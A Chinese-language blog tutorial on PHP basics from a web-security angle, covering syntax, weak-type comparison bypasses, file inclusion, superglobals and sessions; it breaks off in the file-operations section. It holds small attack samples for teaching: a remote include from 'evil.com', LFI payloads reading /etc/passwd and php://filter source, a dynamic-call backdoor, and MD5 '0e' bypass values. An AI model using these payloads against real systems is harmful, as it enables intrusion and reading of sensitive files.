---
title: PHP 基础（肥鱼版）
date: 2026-12-10 18:40:00
tags:
  - PHP
  - 网络安全
  - 笔记
categories:
  - 网安
excerpt: "从零开始的 PHP 基础笔记，偏网络安全视角：语法速查、弱类型、文件包含、文件上传、反序列化、代码审计入门。"
---

> 本文是个人学习笔记，面向想自学 Web 安全的初学者，仅用于授权环境下的学习与自测。

> **这份笔记写给谁**：完全没写过 PHP、但想自学网络安全（代码审计 / 靶场 / CTF）的人。
> **怎么用**：从头顺着看，每一章都有「代码 → 输出 → 说明 → 网安视角」。看不懂的先跳过，第二遍再看。
> **一句话定位**：PHP 是 Web 安全里出现频率最高的语言——大量 CMS、中间件、老系统、靶场代码都是 PHP。你想看懂别人的源码、看懂漏洞报告里的 `$_GET['cmd']`，就必须先会 PHP 基础。
> **约定**：代码块里以 `<?php` 开头的都能直接跑；注释里带 `// 网安` 的是重点提醒。
> **配图**：全文 10 张示意图（请求流程、弱类型比较、数组结构、文件包含、文件上传、反序列化、审计五步法、漏洞三要素、Cookie/Session、超全局变量），看图理解更快。

---

## 目录

1. PHP 是什么，它是怎么跑起来的
2. 环境搭建与第一个程序
3. 基础语法速通
4. 变量与数据类型
5. 类型转换与「弱类型」——网安第一大坑
6. 字符串
7. 数组
8. 运算符
9. 流程控制
10. 函数
11. 作用域
12. 文件包含（include / require）
13. 超全局变量与表单
14. Cookie 与 Session
15. 文件操作与文件上传
16. 面向对象入门
17. 错误与异常
18. 常用内置函数速查
19. 正则表达式
20. 网安视角：危险函数与漏洞对应表
21. 常见 PHP 漏洞逐条拆解
22. 代码审计入门套路
23. php.ini 安全配置
24. 新手练习题目（含答案思路）
25. 学习路线与避坑清单
26. 附录：速查表

---

## 1. PHP 是什么，它是怎么跑起来的

### 1.1 一句话解释

PHP 是一门**运行在服务器上的脚本语言**，专门用来生成网页。你在浏览器里看到的 `.php` 页面，其实是服务器上的 PHP 代码**先执行完**，把执行结果（通常是 HTML）发给浏览器。

![一个 PHP 页面是怎么跑起来的](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-01.png)

**流程文字版**：浏览器请求 `/index.php?id=1` → Web 服务器（Nginx/Apache）发现是 `.php` → 交给 PHP 解释器执行（期间可能查数据库）→ PHP 把生成好的 HTML 返回给浏览器。

**关键点（网安务必记住）**：

- 浏览器**永远拿不到 PHP 源码**，只能拿到执行结果。所以「PHP 源码泄露」一般是配置错误（如 `.php.bak`、`.php~`、`www.zip`）造成的。
- 用户输入（URL 参数、表单、Cookie、Header）会进入 PHP 代码，**一旦代码把用户输入当成代码或 SQL 用，漏洞就来了**。
- PHP 是**弱类型**语言，同一句比较在不同类型下结果不同——这是很多绕过技巧的根源。

### 1.2 为什么网安要学 PHP

| 原因 | 说明 |
| --- | --- |
| 存量最大 | 大量 CMS（Dedecms、Discuz、ThinkPHP、WordPress 插件）、老旧系统都是 PHP |
| 漏洞报告多 | 命令执行、文件包含、反序列化、SQL 注入的经典案例都来自 PHP |
| 代码好读 | 弱类型 + 动态特性，几行代码就能写出一个漏洞，适合入门审计 |
| 靶场友好 | CTF Web 题、DVWA、upload-labs、phpMyAdmin 靶场几乎都是 PHP |
| 面试常问 | 代码审计岗必问 `==` 与 `===`、`disable_functions` 绕过、反序列化 POP 链 |

---

## 2. 环境搭建与第一个程序

### 2.1 三种常见环境

| 方式 | 适合 | 说明 |
| --- | --- | --- |
| phpstudy / 小皮面板 | Windows 新手 | 一键装 Apache/Nginx + PHP + MySQL，图形界面，最省事 |
| 宝塔面板 | Linux 服务器 | 生产环境常用，装完就有 PHP-FPM |
| 命令行 `php -S` | 只学语法 | 不需要 Web 服务器，PHP 自带简易服务器 |

### 2.2 用命令行跑第一段代码

装好 PHP 后（或直接在 phpstudy 的「PHP 命令行」里），新建文件 `hello.php`：

```php
<?php
    echo "Hello, PHP!";
```

在文件所在目录执行：

```bash
php hello.php
```

输出：

```
Hello, PHP!
```

### 2.3 用内置服务器跑网页

```bash
php -S 127.0.0.1:8000
```

然后浏览器访问 `http://127.0.0.1:8000/hello.php`，同样能看到 `Hello, PHP!`。

### 2.4 一个最小的「会收参数」的页面

```php
<?php
    // 从 URL 上取 id，例如 index.php?id=123
    $id = $_GET['id'];
    echo "你传的 id 是：" . $id;
```

访问 `http://127.0.0.1:8000/hello.php?id=123`，页面显示 `你传的 id 是：123`。

> **网安视角**：`$_GET['id']` 就是「用户完全可控的输入」。全文所有漏洞的起点，几乎都是这一句。

---

## 3. 基础语法速通

### 3.1 PHP 标记（代码必须包起来）

```php
<?php
    echo "标准写法，推荐";
?>

<?php echo "短标签，需要 short_open_tag=On"; ?>

<?= "短输出，等价于 echo" ?>
```

- `<?php ... ?>` 是标准写法，HTML 里可以反复切换。
- 文件**只有 PHP 代码时，结尾的 `?>` 建议不写**，避免多余空白字符被输出（会导致 Header 报错）。
- 非 PHP 内容（HTML）会被原样输出：

```php
<?php $name = "肥鱼"; ?>
<h1>你好，<?= $name ?></h1>
```

### 3.2 输出：echo / print / var_dump / print_r

```php
<?php
    echo "echo 可以输出多个值", "用逗号分隔", "\n";
    print "print 只能输出一个值\n";

    $arr = ['a' => 1, 'b' => [2, 3]];

    print_r($arr);      // 打印数组结构，适合看数据
    var_dump($arr);     // 打印结构 + 类型 + 长度，调试神器
```

`var_dump` 的输出：

```
array(2) {
  ["a"]=>
  int(1)
  ["b"]=>
  array(2) {
    [0]=> int(2)
    [1]=> int(3)
  }
}
```

| 函数 | 用途 | 是否返回字符串 |
| --- | --- | --- |
| `echo` | 最快，输出字符串 | 否 |
| `print` | 输出一个值 | 返回 1 |
| `print_r` | 看数组 / 对象结构 | 可 `true` 返回字符串 |
| `var_dump` | 看类型和值，调试首选 | 否 |
| `var_export` | 输出合法 PHP 代码形式 | 可返回 |
| `printf` / `sprintf` | 格式化输出 | `sprintf` 返回字符串 |

> **网安视角**：`var_dump($_GET)` 是审计 / 打靶时最常用的「看参数到底变成了什么类型」的手段（比如 `id[]=1` 传数组）。

### 3.3 注释

```php
<?php
    // 单行注释（C++ 风格）
    # 单行注释（Shell 风格）
    /*
       多行注释
    */
```

### 3.4 语句结束符

每句代码以 **分号 `;`** 结尾，漏写会直接报 `syntax error`。这是新手最常见的错误。

### 3.5 大小写规则

```php
<?php
    Echo "关键字不区分大小写";
    $Name = "变量名区分大小写";
    echo $name;   // 报错：变量 $name 不存在
```

- 关键字、函数名、类名：**不区分**大小写。
- **变量名：区分**大小写。

---

## 4. 变量与数据类型

### 4.1 变量

PHP 变量以 `$` 开头，**不需要声明类型**，赋值即创建。

```php
<?php
    $name = "肥鱼";
    $age  = 18;
    $pi   = 3.14;
    $ok   = true;

    echo $name;   // 肥鱼
```

命名规则：

- 必须以字母或下划线开头，可含数字。
- 区分大小写。
- 不能用关键字（`if`、`echo` 等）。

### 4.2 八种数据类型

| 分类 | 类型 | 例子 | 说明 |
| --- | --- | --- | --- |
| 标量 | `string` 字符串 | `"abc"` | 文本 |
| 标量 | `int` 整型 | `123` | 整数 |
| 标量 | `float` 浮点 | `3.14` | 小数 |
| 标量 | `bool` 布尔 | `true` / `false` | 真假 |
| 复合 | `array` 数组 | `[1, 2]` | 有序映射，可当列表也可当字典 |
| 复合 | `object` 对象 | `new User()` | 类的实例 |
| 特殊 | `null` 空 | `null` | 表示「没有值」 |
| 特殊 | `resource` 资源 | `fopen()` 的返回值 | 文件、数据库连接等句柄 |

判断类型的函数：

```php
<?php
    var_dump(is_string("a"));  // bool(true)
    var_dump(is_int(1));       // bool(true)
    var_dump(is_array([]));    // bool(true)
    var_dump(is_numeric("12"));    // bool(true)  "12" 是数字字符串
    var_dump(is_numeric("12abc")); // bool(false)
    echo gettype(3.14);        // double
```

### 4.3 变量的「真假」——if 里什么算假

以下值在 `if` 里都被当成 **false**：

```php
<?php
    // false, 0, 0.0, "", "0", [], null
    if ("0") {
        echo "这里不会执行";
    } else {
        echo "字符串 \"0\" 是假！";
    }
```

> **网安视角**：`"0"` 为假、`[]` 为假，导致很多「判断是否为空」的代码可以用特殊值绕过。比如 `if (!$password)` 传 `0` 就跳过了。

### 4.4 可变变量（$$）

变量的名字可以是一个变量的值：

```php
<?php
    $a = "hello";
    $$a = "world";     // 等价于 $hello = "world";
    echo $hello;       // world
```

> **网安视角**：`$$` 是「变量覆盖」漏洞的经典来源。配合 `extract()` / `parse_str()`，攻击者可以覆盖 `$is_admin` 这种关键变量。

### 4.5 常量

```php
<?php
    define("SITE", "fatfish");      // 运行时定义，可放表达式
    const VERSION = "1.0";          // 编译期定义，推荐

    echo SITE;                      // 注意：常量不加 $
    echo constant("SITE");          // 用字符串取常量

    var_dump(defined("SITE"));      // bool(true)
```

**魔术常量**（随位置自动变化）：

| 常量 | 含义 |
| --- | --- |
| `__FILE__` | 当前文件完整路径 |
| `__DIR__` | 当前文件目录 |
| `__LINE__` | 当前行号 |
| `__FUNCTION__` | 当前函数名 |
| `__CLASS__` | 当前类名 |
| `__METHOD__` | 当前方法名（含类名） |

> **网安视角**：`__DIR__` 常被用于 `include __DIR__ . "/config.php"`，这种写法能防目录穿越式包含；写 `include $_GET['page']` 就是漏洞。

---

## 5. 类型转换与「弱类型」——网安第一大坑

![== 与 === 的区别](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-02.png)

### 5.1 自动类型转换

PHP 会根据上下文自动转：

```php
<?php
    echo "10" + 5;        // 15   字符串变数字
    echo "10abc" + 5;     // 15   只取前面的数字部分
    echo "abc" + 5;       // 5    没有数字部分按 0 算
    echo 1 . 2;           // "12" 点号是拼接
```

### 5.2 强制转换

```php
<?php
    $a = "123";
    var_dump((int)$a);     // int(123)
    var_dump((string)123); // string(3) "123"
    var_dump((bool)"0");   // bool(false)
    var_dump((array)"x");  // array(1) { [0]=> string(1) "x" }
    var_dump((int)"1e3");  // int(1000)
    var_dump((int)"abc");  // int(0)
```

常用函数版：

```php
<?php
    intval("12abc");      // 12
    floatval("1.5abc");   // 1.5
    strval(123);          // "123"
    settype($x, "integer"); // 直接改变量类型
```

### 5.3 `==` 与 `===`（必须背下来）

| 运算符 | 名称 | 规则 |
| --- | --- | --- |
| `==` | 松散比较 | **先转类型再比较** |
| `===` | 严格比较 | **类型和值都要一样** |

```php
<?php
    var_dump(0 == "a");    // bool(true)   历史上：字符串转数字为 0
    var_dump("1" == "1");  // bool(true)
    var_dump("1" == "01"); // bool(true)   都转成数字 1
    var_dump("10" == "1e1"); // bool(true) 1e1 = 10
    var_dump(100 == "1e2");  // bool(true) 100 == 100.0
    var_dump("abc" == 0);  // bool(true)  （PHP 8 已改为 false）

    var_dump("1" === 1);   // bool(false) 类型不同
    var_dump(null == false); // bool(true) 弱比较下相等
    var_dump(null === false); // bool(false)
```

### 5.4 0e 漏洞（MD5 绕过）

老版本 PHP（< 8）里，两个**看起来不同的字符串**，如果都被当成数字 `0`，会相等：

```php
<?php
    // 这两个 MD5 都是 0e 开头，弱比较时被当成 0 == 0
    $a = "QNKCDZO";              // md5 = 0e830400451993494058024219903391
    $b = "240610708";            // md5 = 0e462097431906509019562988736854

    var_dump(md5($a) == md5($b));   // bool(true)  ← 绕过
    var_dump(md5($a) === md5($b));  // bool(false) ← 严格比较才安全
```

> **网安视角**：登录逻辑写 `if ($_POST['password'] == $row['password'])` 就可能被绕过。修复方案：一律用 `===`，密码用 `password_hash()` / `password_verify()`。

### 5.5 `strcmp` 与数组绕过

```php
<?php
    // 老版本：strcmp 传入数组返回 NULL，NULL 参与 == 判断可能为真
    var_dump(@strcmp("abc", []) == 0);   // 某些版本 true

    // in_array 第三参数 false 时是松散比较
    var_dump(in_array("1abc", [1, 2, 3]));        // bool(true) 危险
    var_dump(in_array("1abc", [1, 2, 3], true));  // bool(false) 安全
```

> **网安视角**：`in_array` / `array_search` 忘记加 `true`，是审计里的高频低危转高危点。

### 5.6 数字字符串与 `is_numeric`

```php
<?php
    var_dump(is_numeric("0x1A"));   // PHP 7: false；旧版本行为不同
    var_dump("0x1A" == 26);         // false（字符串不按 16 进制解析）
    var_dump((int)"0x1A");          // 0
    var_dump(is_numeric(" 12 "));   // true（前后空格允许）
    var_dump(is_numeric("12\n"));   // true（PHP 8 前允许尾部空白）
```

---

## 6. 字符串

### 6.1 单引号 vs 双引号（重点）

```php
<?php
    $name = "肥鱼";
    echo 'Hello $name';      // Hello $name   ← 单引号不解析变量
    echo "Hello $name";      // Hello 肥鱼    ← 双引号解析变量

    echo 'C:\path\to';       // 单引号只认 \\ 和 \'
    echo "第一行\n第二行";    // 双引号支持转义 \n \t \r \" \$ 等
```

| 特性 | 单引号 | 双引号 |
| --- | --- | --- |
| 解析变量 | 否 | 是 |
| 转义 `\n` `\t` | 否（原样） | 是 |
| 速度 | 略快 | 略慢 |

### 6.2 双引号里的复杂变量

```php
<?php
    $arr = ['name' => '肥鱼'];
    echo "名字是：{$arr['name']}";   // 用 {} 包住复杂表达式
    echo "名字是：$arr[name]";       // 简单下标也可以（不加引号）
```

### 6.3 heredoc / nowdoc（多行文本）

```php
<?php
    $name = "肥鱼";

    // heredoc：解析变量，像双引号
    $a = <<<EOT
    你好 $name
    第二行
    EOT;

    // nowdoc：不解析变量，像单引号
    $b = <<<'EOT'
    你好 $name
    EOT;

    echo $a;
```

### 6.4 常用字符串函数

```php
<?php
    $s = "Hello World";

    echo strlen($s);                 // 11  字节长度（中文一个字 3 字节）
    echo mb_strlen("中文", "UTF-8");  // 2   字符长度
    echo strtoupper($s);             // HELLO WORLD
    echo strtolower($s);             // hello world
    echo ucfirst("abc");             // Abc
    echo trim("  abc  ");            // abc   去首尾空白
    echo str_replace("World", "PHP", $s);  // Hello PHP
    echo substr($s, 0, 5);           // Hello  截取
    echo strpos($s, "World");        // 6      找不到返回 false
    echo str_repeat("ab", 3);        // ababab
    echo strrev("abc");              // cba
    echo implode(",", ["a","b","c"]); // a,b,c   数组转字符串
    print_r(explode(",", "a,b,c"));  // 字符串转数组
    echo str_pad("5", 3, "0", STR_PAD_LEFT); // 005
    echo md5("123");                 // 32 位十六进制
    echo sha1("123");                // 40 位
    echo urlencode("a b&c");         // a+b%26c
    echo htmlspecialchars("<script>"); // &lt;script&gt;  XSS 防御
```

> **网安视角**：`htmlspecialchars($input, ENT_QUOTES, 'UTF-8')` 是输出到 HTML 时的标准防御；`md5()` 用于密码是错的，用于「文件校验/签名」也要注意 0e 问题。

### 6.5 字符串下标

```php
<?php
    $s = "abc";
    echo $s[0];     // a
    echo $s[-1];    // c  （PHP 7.1+ 支持负数）
    $s[0] = "X";    // 可改单个字符 → "Xbc"
```

---

## 7. 数组

PHP 的数组是**有序哈希表**，既能当列表，也能当字典。

![PHP 数组结构](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-03.png)

### 7.1 两种写法

```php
<?php
    // 索引数组（下标 0,1,2...）
    $list = [1, 2, 3];
    $old  = array(1, 2, 3);     // 老写法

    // 关联数组（键 => 值）
    $user = [
        'name' => '肥鱼',
        'age'  => 18,
        'tags' => ['web', 'php'],
    ];

    echo $user['name'];          // 肥鱼
    echo $list[1];               // 2
    echo $user['tags'][0];       // web
```

### 7.2 增删改查

```php
<?php
    $a = ['x' => 1];

    $a['y'] = 2;          // 新增
    $a['x'] = 100;        // 修改
    unset($a['y']);       // 删除
    var_dump(isset($a['y']));       // bool(false)
    var_dump(array_key_exists('y', $a)); // bool(false)

    $list = [1, 2];
    $list[] = 3;          // 追加到末尾
    array_push($list, 4); // 同效
    array_pop($list);     // 弹出末尾
    array_shift($list);   // 弹出开头
    array_unshift($list, 0); // 插入开头
```

### 7.3 遍历

```php
<?php
    $user = ['name' => '肥鱼', 'age' => 18];

    foreach ($user as $key => $value) {
        echo "$key = $value\n";
    }

    $nums = [1, 2, 3];
    foreach ($nums as $n) {
        echo $n;
    }

    for ($i = 0; $i < count($nums); $i++) {
        echo $nums[$i];
    }
```

### 7.4 常用数组函数

```php
<?php
    $a = [3, 1, 2];

    sort($a);                    // 升序，改变原数组
    rsort($a);                   // 降序
    print_r(array_reverse($a));  // 反转（返回新数组）
    echo count($a);              // 元素个数
    echo array_sum([1,2,3]);     // 6
    echo implode(",", $a);       // 转字符串
    print_r(array_keys(["a"=>1]));   // ["a"]
    print_r(array_values(["a"=>1])); // [1]
    print_r(array_merge([1,2], [3]));   // [1,2,3]
    print_r(array_unique([1,1,2]));     // [1,2]
    print_r(array_slice([1,2,3,4], 1, 2)); // [2,3]
    print_r(array_map('strtoupper', ['a','b'])); // ["A","B"]
    print_r(array_filter([0,1,2,3], fn($x) => $x > 1)); // [1=>2, 2=>3]
    var_dump(in_array(1, [1,2]));       // true（注意第三个参数 true）
    var_dump(array_search(2, [1,2,3])); // 1（返回键）
```

### 7.5 数组相关的「网安味道」

```php
<?php
    // 用户传 ?id[]=1 时，$_GET['id'] 变成数组
    // 如果代码直接拼接 SQL：id = "Array" 会报错；如果代码做了类型判断不严则绕过

    $ids = $_GET['id'];          // ?id[]=1&id[]=2
    var_dump($ids);              // array(2) { [0]=> string(1) "1" ... }

    // 数组绕过典型：md5(array) 会报错，部分老版本返回 NULL
    @md5([]);                    // Warning，返回 null

    // 数组绕过典型：strpos 需要字符串，传数组某些版本返回 null，可绕过过滤
    var_dump(@strpos([], "flag") === false);  // 结果依赖版本，审计要试
```

> **网安视角**：**传数组**是绕过 `strpos` / `preg_match` / `md5` / `strcmp` 类过滤的万能思路之一。审计时看到「先过滤再使用」的代码，先想能不能把参数变成数组。

---

## 8. 运算符

### 8.1 算术运算符

```php
<?php
    echo 10 + 3;   // 13
    echo 10 - 3;   // 7
    echo 10 * 3;   // 30
    echo 10 / 3;   // 3.333...
    echo 10 % 3;   // 1  取余
    echo 2 ** 10;  // 1024  幂
    echo -5;       // -5
```

### 8.2 赋值运算符

```php
<?php
    $a = 10;
    $a += 5;    // 15
    $a -= 3;    // 12
    $a *= 2;    // 24
    $a /= 4;    // 6
    $a %= 4;    // 2
    $a .= "x";  // "2x"  拼接赋值
    $a ??= "默认值";  // 若 $a 为 null 才赋值
```

### 8.3 比较运算符

```php
<?php
    var_dump(1 == 1);      // true
    var_dump(1 === 1);     // true
    var_dump(1 != 2);      // true
    var_dump(1 <> 2);      // true   同 !=
    var_dump(1 !== "1");   // true
    var_dump(1 < 2);       // true
    var_dump(1 <=> 2);     // -1   太空船：小于返回 -1，等于 0，大于 1
```

### 8.4 逻辑运算符

```php
<?php
    var_dump(true && false);  // false
    var_dump(true || false);  // true
    var_dump(!true);          // false
    var_dump(true and false); // false（优先级极低，注意）
    var_dump(true xor true);  // false
```

> **网安视角**：`&&` 和 `and` 优先级不同，`$a = true and false` 会先把 `true` 赋给 `$a`，再算 `and`。审计时这种「看起来是判断其实没判断」的写法很致命。

### 8.5 三元与空合并

```php
<?php
    $name = "肥鱼";
    echo $name ?: "匿名";          // 肥鱼（?: 左边为真就取左边）
    echo $age ?? "未设置";          // 未设置（?? 只判断 null / 未定义）

    // 老写法：@ 抑制错误
    $x = @$_GET['not_exist'];
```

### 8.6 其他

```php
<?php
    $a = null;
    echo @$a;            // @ 抑制错误提示（不要滥用）

    echo `whoami`;       // 反引号 = 执行系统命令（危险函数！）
    echo 1 <=> 0;        // 1
```

> **网安视角**：**反引号** ` 和 `shell_exec` 等价，是命令执行漏洞最常见的写法之一。审计搜 `\`` 和 `system`、`exec`。

### 8.7 运算符优先级（记住关键几条）

从高到低（节选）：

1. `**`
2. `++ -- ~`
3. `instanceof`
4. `!`
5. `* / %`
6. `+ - .`（PHP 8 起 `.` 优先级低于 `+ -`）
7. `< <= > >=`
8. `== != === !==`
9. `&&`
10. `||`
11. `??`
12. `?:`
13. `= += -= ...`
14. `and`
15. `xor`
16. `or`

> **建议**：不确定就加括号。审计时注意 `$a = $b or die()` 这种「赋值永远成功」的坑。

---

## 9. 流程控制

### 9.1 if / elseif / else

```php
<?php
    $score = 85;

    if ($score >= 90) {
        echo "优秀";
    } elseif ($score >= 60) {
        echo "及格";
    } else {
        echo "不及格";
    }
```

替代语法（模板里常见）：

```php
<?php if ($login): ?>
    <p>欢迎回来</p>
<?php else: ?>
    <p>请登录</p>
<?php endif; ?>
```

### 9.2 switch

```php
<?php
    $cmd = "a";

    switch ($cmd) {
        case "a":
            echo "执行 A";
            break;          // 忘了 break 会「贯穿」到下一个 case
        case "b":
            echo "执行 B";
            break;
        default:
            echo "未知";
    }
```

> **网安视角**：`switch` 是**松散比较**，`switch ("0")` 和 `case 0` 会匹配；有些过滤分支可以用类型差异绕过。

### 9.3 while / do-while / for

```php
<?php
    $i = 0;
    while ($i < 3) {
        echo $i;      // 012
        $i++;
    }

    $j = 0;
    do {
        echo $j;      // 至少执行一次
        $j++;
    } while ($j < 0);

    for ($k = 0; $k < 3; $k++) {
        echo $k;      // 012
    }
```

### 9.4 foreach

```php
<?php
    foreach ([1,2,3] as $v) {
        echo $v;
    }

    foreach (['a'=>1] as $k => $v) {
        echo "$k=$v";
    }
```

### 9.5 break / continue / goto

```php
<?php
    for ($i = 0; $i < 5; $i++) {
        if ($i == 2) continue;   // 跳过本次
        if ($i == 4) break;      // 结束循环
        echo $i;
    }

    // break 2 跳出两层
    foreach ([1,2] as $a) {
        foreach ([3,4] as $b) {
            break 2;
        }
    }
```

### 9.6 include 与流程控制

```php
<?php
    // 常见路由写法（也是文件包含漏洞的形状）
    $page = $_GET['page'] ?? 'home';
    include $page . ".php";
```

> **网安视角**：上面这段就是「本地文件包含（LFI）」。传 `?page=../../etc/passwd` 或 `?page=php://filter/...` 就能读文件。

---

## 10. 函数

### 10.1 定义与调用

```php
<?php
    function add($a, $b) {
        return $a + $b;
    }

    echo add(1, 2);   // 3
```

### 10.2 参数

```php
<?php
    // 默认值
    function hello($name = "游客") {
        return "你好，$name";
    }
    echo hello();        // 你好，游客

    // 引用传参（函数内改值会影响外面）
    function plusOne(&$n) {
        $n++;
    }
    $x = 1;
    plusOne($x);
    echo $x;             // 2

    // 可变参数
    function sum(...$nums) {
        return array_sum($nums);
    }
    echo sum(1, 2, 3);   // 6

    // 类型声明（PHP 7+）
    function mul(int $a, int $b): int {
        return $a * $b;
    }
```

### 10.3 返回值

```php
<?php
    function div($a, $b) {
        if ($b == 0) {
            return false;      // 提前返回
        }
        return $a / $b;
    }

    function nothing() { }     // 没有 return 返回 null
```

### 10.4 匿名函数与闭包

```php
<?php
    $f = function ($x) {
        return $x * 2;
    };
    echo $f(3);   // 6

    // use 引入外部变量
    $base = 10;
    $g = function ($x) use ($base) {
        return $x + $base;
    };
    echo $g(5);   // 15

    // 箭头函数（PHP 7.4+）
    $h = fn($x) => $x * 2;
    echo $h(3);   // 6
```

### 10.5 可变函数

函数名可以存在变量里：

```php
<?php
    $fn = "system";
    $fn("whoami");       // 等价于 system("whoami")  ← 一句话命令执行

    $name = "strtoupper";
    echo $name("abc");   // ABC
```

> **网安视角**：`$fn = $_GET['f']; $fn($_GET['p']);` 就是最经典的**动态调用后门**。审计时看到 `$var(...)` 形式要警惕。

### 10.6 递归

```php
<?php
    function fact($n) {
        return $n <= 1 ? 1 : $n * fact($n - 1);
    }
    echo fact(5);   // 120
```

> **网安视角**：递归 + 用户可控深度 = DoS；反序列化 POP 链也常靠递归调用魔术方法。

---

## 11. 作用域

PHP 函数内部**看不到**外部变量（和 JS 不同）。

```php
<?php
    $g = "全局";

    function test() {
        // echo $g;            // 报错：未定义
        global $g;             // 声明后可用
        echo $g;

        // 或者用超全局数组
        echo $GLOBALS['g'];
    }
```

### static 变量（只初始化一次）

```php
<?php
    function counter() {
        static $n = 0;   // 只初始化一次
        $n++;
        return $n;
    }

    echo counter();  // 1
    echo counter();  // 2
```

> **网安视角**：`global` + 用户可控变量 = 变量覆盖的高危组合。审计时找 `global $xxx` 后接 `extract()` 的代码。

---

## 12. 文件包含（include / require）

### 12.1 四个包含语句

| 语句 | 失败时 | 适用 |
| --- | --- | --- |
| `include` | 警告，继续执行 | 一般包含 |
| `include_once` | 警告，继续执行，只包含一次 | 防重复定义 |
| `require` | **致命错误，停止** | 必须存在的文件（如配置文件） |
| `require_once` | 致命错误，只包含一次 | 类文件 |

```php
<?php
    include "header.php";
    require_once "config.php";
```

### 12.2 路径写法

```php
<?php
    include "inc/a.php";                  // 相对当前工作目录
    include "./inc/a.php";
    include "../a.php";
    include __DIR__ . "/a.php";           // 绝对路径，最稳
    include "http://evil.com/shell.txt";  // 远程包含（需 allow_url_include=On）
```

![文件包含漏洞示意](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-04.png)

### 12.3 支持的伪协议（审计必背）

| 协议 | 用途 | 前提 |
| --- | --- | --- |
| `file://` | 读本地文件 | 无 |
| `php://filter` | 读源码 / 编码绕过 | 无 |
| `php://input` | 读 POST 原始数据 | 无 |
| `data://` | 直接当文件内容，可执行 PHP | `allow_url_include=On` |
| `phar://` | 触发反序列化 | 无（常用于绕过上传） |
| `zip://` | 读压缩包内文件 | 上传 zip 后 |
| `http://` | 远程文件包含 RFI | `allow_url_include=On` |

示例：

```php
<?php
    // ?page=php://filter/read=convert.base64-encode/resource=index.php
    echo file_get_contents($_GET['page']);
```

> **网安视角**：`include` + 用户可控 = **文件包含漏洞（LFI/RFI）**。常见利用链：包含日志文件、包含上传的图片马、`php://filter` 读源码、`data://` 直接执行。

---

## 13. 超全局变量与表单

![九个超全局变量](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-10.png)

### 13.1 九个超全局变量（函数内外都能用）

| 变量 | 内容 |
| --- | --- |
| `$_GET` | URL 查询串参数 |
| `$_POST` | POST 表单 / JSON 需要另外读 |
| `$_REQUEST` | GET + POST + COOKIE（默认） |
| `$_COOKIE` | Cookie |
| `$_SESSION` | 会话数据（需 `session_start()`） |
| `$_FILES` | 上传的文件信息 |
| `$_SERVER` | 服务器和执行环境信息 |
| `$_ENV` | 环境变量 |
| `$GLOBALS` | 所有全局变量 |

### 13.2 $_SERVER 常用字段

```php
<?php
    echo $_SERVER['REMOTE_ADDR'];      // 客户端 IP（可能被 XFF 伪造）
    echo $_SERVER['HTTP_USER_AGENT'];  // UA
    echo $_SERVER['HTTP_X_FORWARDED_FOR']; // 代理头，可伪造
    echo $_SERVER['REQUEST_METHOD'];   // GET / POST
    echo $_SERVER['REQUEST_URI'];      // 完整请求路径
    echo $_SERVER['SCRIPT_NAME'];      // 当前脚本
    echo $_SERVER['DOCUMENT_ROOT'];    // 站点根目录
    echo $_SERVER['PHP_SELF'];         // 当前脚本路径（XSS 经典来源）
```

> **网安视角**：`$_SERVER['PHP_SELF']` 未过滤直接输出到 `<form action="">` = 反射型 XSS；`HTTP_X_FORWARDED_FOR` 可伪造 = IP 限制绕过。

### 13.3 GET 与 POST

```html
<!-- form.html -->
<form action="login.php" method="post">
    用户名：<input type="text" name="user">
    密码：<input type="password" name="pwd">
    <input type="submit" value="登录">
</form>
```

```php
<?php
    // login.php
    $user = $_POST['user'];
    $pwd  = $_POST['pwd'];
    echo "收到：$user / $pwd";
```

| 对比 | GET | POST |
| --- | --- | --- |
| 参数位置 | URL 上 | 请求体 |
| 长度限制 | 有（浏览器/服务器） | 基本无 |
| 可见性 | 地址栏可见、会进日志 | 不在 URL（仍可被抓包） |
| 用途 | 查询、分页 | 提交、登录、上传 |

读取原始请求体（接收 JSON）：

```php
<?php
    $raw = file_get_contents("php://input");
    $data = json_decode($raw, true);
    var_dump($data);
```

### 13.4 判断请求方式

```php
<?php
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        // 处理表单
    }
```

### 13.5 一个完整的迷你留言板（练手用）

```php
<?php
    // 保存到文件，仅练手，不要用于生产
    $file = __DIR__ . "/msg.txt";

    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        $msg = trim($_POST['msg'] ?? '');
        if ($msg !== '') {
            file_put_contents($file, $msg . "\n", FILE_APPEND);
        }
    }

    $lines = file_exists($file) ? file($file, FILE_IGNORE_NEW_LINES) : [];
?>

<form method="post">
    <input name="msg" placeholder="说点什么">
    <button>提交</button>
</form>

<ul>
<?php foreach ($lines as $l): ?>
    <li><?= htmlspecialchars($l, ENT_QUOTES, 'UTF-8') ?></li>
<?php endforeach; ?>
</ul>
```

---

## 14. Cookie 与 Session

### 14.1 Cookie（存在客户端）

```php
<?php
    // 设置：名字、值、过期时间、路径、域名、是否仅 HTTPS
    setcookie("user", "feiyu", time() + 3600, "/");

    // 读取
    echo $_COOKIE['user'] ?? '无';

    // 删除：把过期时间设为过去
    setcookie("user", "", time() - 1);
```

### 14.2 Session（存在服务端）

```php
<?php
    session_start();              // 必须最先调用

    $_SESSION['uid'] = 1;         // 写入
    echo $_SESSION['uid'];        // 读取

    unset($_SESSION['uid']);      // 删除单个
    session_destroy();            // 销毁全部
```

流程：

```
用户登录 → 服务器生成 session_id → 通过 Cookie(PHPSESSID) 发给浏览器
         → 浏览器每次请求带上它 → 服务器按 id 找到对应用户的数据
```

![Cookie 与 Session 的区别](https://Feng9527-alt.github.io/Feng.github.io/images/php-basic/php-basic-09.png)

### 14.3 Cookie vs Session

| 对比 | Cookie | Session |
| --- | --- | --- |
| 存储位置 | 浏览器 | 服务器 |
| 安全性 | 可被篡改、可读 | 相对安全（id 仍可被偷） |
| 容量 | 约 4KB | 无硬限制（受配置影响） |
| 生命周期 | 可长期 | 默认浏览器关闭失效 |

> **网安视角**：
> - Cookie 里存 `role=user` 且服务端直接信任 → **越权/身份伪造**。
> - Session 文件默认在 `/tmp/sess_<id>` → 常被 LFI 结合利用。
> - Cookie 里的序列化数据 → **反序列化漏洞**（如 `ThinkPHP`、`Shiro` 类）。

---

## 15. 文件操作与文件上传

### 15.1 读文件

```php
<?php
    echo file_get_contents("/etc/passwd");         // 整个读成字符串
    readfile("/etc/passwd");                        // 直接输出

